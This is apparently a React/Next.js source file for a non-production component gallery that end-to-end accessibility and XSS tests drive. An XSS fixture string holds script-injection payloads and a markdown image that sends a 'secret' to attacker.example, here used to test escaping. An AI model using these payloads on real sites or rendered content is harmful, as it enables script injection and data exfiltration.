"use client";

/**
 * Non-production component gallery (BP-02 scope). Renders every design-system component in
 * its states; this is the surface the axe, keyboard, reflow and XSS e2e runs drive. Every
 * control carries its data-contract so the control inventory covers it.
 */
import { useEffect, useRef, useState } from "react";
import dynamic from "next/dynamic";
import { readE2EConfig, type E2EConfig } from "@/lib/app/fakes-bridge";
import { nowMs } from "@/lib/clock";
import { UndoController, type ActivityEntry } from "@/lib/ui/undo";
import { PlainText } from "@/lib/ui/plain-text";

import { GlanceCell } from "@/components/ds/GlanceCell";
import { DecisionPanel } from "@/components/ds/DecisionPanel";
import { EvidenceList } from "@/components/ds/EvidenceList";
import { Disclosure } from "@/components/ds/Disclosure";
import { UndoToast } from "@/components/ds/UndoToast";
import { ActivityLog } from "@/components/ds/ActivityLog";
import { StatusLine } from "@/components/ds/StatusLine";
import { Chart } from "@/components/ds/Chart";
import { StackTable } from "@/components/ds/StackTable";
import { EmptyState } from "@/components/ds/EmptyState";
import { MeetingCard } from "@/components/ds/MeetingCard";
import { FieldError } from "@/components/ds/FieldError";
import { AiWrongNote } from "@/components/ds/AiWrongNote";
import { WorkspaceSwitcher } from "@/components/ds/WorkspaceSwitcher";
import { NewVersionBanner } from "@/components/ds/NewVersionBanner";
import { UpdateReadyBanner } from "@/components/ds/UpdateReadyBanner";

// BP-05a: the CRIT.override fixture opens the browser database, so it loads on demand (UI-92) and
// only when Playwright asks for a researched account (until BP-06's account page).
const CriteriaFixture = dynamic(() => import("@/components/research/CriteriaFixture").then((m) => m.CriteriaFixture), { ssr: false });

const XSS =
  "company <b>name</b> <img src=x onerror=alert(1)> <svg/onload=alert(1)> reply: <a href=javascript:alert(1)>hi</a> ![](https://attacker.example/?q=secret)";

export default function GalleryPage() {
  const [activity, setActivity] = useState<ActivityEntry[]>([]);
  const [status, setStatus] = useState("");
  const [toast, setToast] = useState<{ message: string } | null>(null);
  const [read, setRead] = useState(false);
  const ctl = useRef<UndoController | null>(null);
  if (!ctl.current) ctl.current = new UndoController({ nowMs, writeAudit: () => {} });

  const [criteriaCfg, setCriteriaCfg] = useState<E2EConfig | null>(null);

  useEffect(() => {
    document.body.dataset.hydrated = "true";
    const cfg = readE2EConfig(process.env.NEXT_PUBLIC_APP_ENV);
    if (cfg?.seedAccount) setCriteriaCfg(cfg);
  }, []);

  const onDemo = async () => {
    await ctl.current!.perform({
      action: "mark_read",
      subject: "Jane Doe",
      apply: () => setRead(true),
      revert: () => setRead(false),
    });
    setStatus("Marked as read.");
    setToast({ message: "Marked as read." });
    setActivity(ctl.current!.activity());
  };
  const onUndo = async () => {
    await ctl.current!.undo();
    setStatus("Undone.");
    setToast(null);
    setActivity(ctl.current!.activity());
  };

  return (
    <main className="gallery">
      <h1>Component gallery</h1>
      <p className="wrap">
        Non-production. Every component in every state for the axe, keyboard, reflow and
        untrusted-text runs.
      </p>

      <StatusLine message={status} />

      <section aria-labelledby="g-glance">
        <h2 id="g-glance">Glance</h2>
        <div className="glance-strip">
          <GlanceCell
            id="g-replies"
            label="Replies"
            value={3}
            status="Needs you"
            info={{ label: "What are replies?", text: "Real replies from people, not auto-replies." }}
            action={{ contract: "CMP.glance.action", label: "Review", onClick: () => setStatus("Opened review.") }}
          />
          <GlanceCell id="g-meetings" label="Meetings" value={0} status="Ready" />
        </div>
      </section>

      <section aria-labelledby="g-decision">
        <h2 id="g-decision">Decision</h2>
        <DecisionPanel
          headline="Reach out this week"
          person={{ initials: "JD", name: "Jane Doe", role: "Head of Operations" }}
          stats={{ emails: 4, linkedin: 2, overDays: 15 }}
          actions={[
            { contract: "GALLERY.approve", label: "Approve", primary: true },
            { contract: "GALLERY.edit", label: "Edit" },
            { contract: "GALLERY.skip", label: "Skip" },
          ]}
          voiceNote="Likely to expand the ops team this quarter."
        />
        <AiWrongNote />
        <EvidenceList
          items={[
            { text: "Hiring a second ops analyst", source: "LinkedIn · Jun" },
            { text: "Uses the same billing tool as your 2 best customers", source: "Site" },
          ]}
        />
        <Disclosure id="g-seq" label="Show sequence" contract="CMP.disclosure.sequence">
          <p className="wrap">Day 1 intro, Day 3 nudge, Day 7 bump.</p>
        </Disclosure>
        <Disclosure id="g-crit" label="All 10 criteria" contract="CMP.disclosure.criteria">
          <p className="wrap">Meets 7 of 10.</p>
        </Disclosure>
      </section>

      <section aria-labelledby="g-demo">
        <h2 id="g-demo">Undo demo</h2>
        <p className="wrap">Item is {read ? "read" : "unread"}.</p>
        <button type="button" className="btn" data-contract="GALLERY.demo_reversible" onClick={onDemo}>
          Mark as read
        </button>
        {toast ? (
          <UndoToast
            message={toast.message}
            undo={{ contract: "CMP.undo", label: "Undo" }}
            onUndo={onUndo}
            onClose={() => setToast(null)}
          />
        ) : null}
        <ActivityLog entries={activity} />
      </section>

      <section aria-labelledby="g-chart">
        <h2 id="g-chart">Chart</h2>
        <Chart
          caption="Replies per day"
          summary="10 replies over 3 days."
          data={[
            { label: "Mon", value: 3 },
            { label: "Tue", value: 5 },
            { label: "Wed", value: 2 },
          ]}
        />
      </section>

      <section aria-labelledby="g-table">
        <h2 id="g-table">Table</h2>
        <StackTable
          caption="Accounts"
          columns={[
            { key: "name", header: "Account" },
            { key: "replies", header: "Replies" },
          ]}
          rows={[
            { name: "Acme Operations and Logistics Group International", replies: 3 },
            { name: "Globex", replies: 1 },
          ]}
        />
      </section>

      <section aria-labelledby="g-empty">
        <h2 id="g-empty">Empty state</h2>
        <EmptyState
          status="All clear"
          teach="New replies will show here the moment someone answers."
          action={{ contract: "CMP.empty.action", label: "Review accounts", href: "/" }}
        />
      </section>

      <section aria-labelledby="g-meeting">
        <h2 id="g-meeting">Meeting</h2>
        <MeetingCard
          person="Jane Doe"
          sayThis="Ask how the ops hire is going."
          background="Hiring a second analyst; uses the same billing tool as two of your best customers."
        />
      </section>

      <section aria-labelledby="g-field">
        <h2 id="g-field">Form error</h2>
        <label htmlFor="g-instruction">Instruction</label>
        <input id="g-instruction" aria-invalid="true" aria-describedby="g-instruction-error" defaultValue="" />
        <FieldError fieldId="g-instruction" message="Keep it under 280 characters." />
      </section>

      <section aria-labelledby="g-switch">
        <h2 id="g-switch">Workspace switcher</h2>
        <WorkspaceSwitcher current="Lane" workspaces={["Lane", "Demo Co"]} />
      </section>

      <section aria-labelledby="g-banner">
        <h2 id="g-banner">Update banners</h2>
        <NewVersionBanner onReload={() => setStatus("Reload requested.")} />
        <UpdateReadyBanner onReload={() => setStatus("Back up and reload requested.")} />
      </section>

      {criteriaCfg ? <CriteriaFixture cfg={criteriaCfg} /> : null}

      <section aria-labelledby="g-xss">
        <h2 id="g-xss">Untrusted text</h2>
        <div data-testid="xss-fixture" className="wrap">
          <PlainText>{XSS}</PlainText>
        </div>
      </section>
    </main>
  );
}
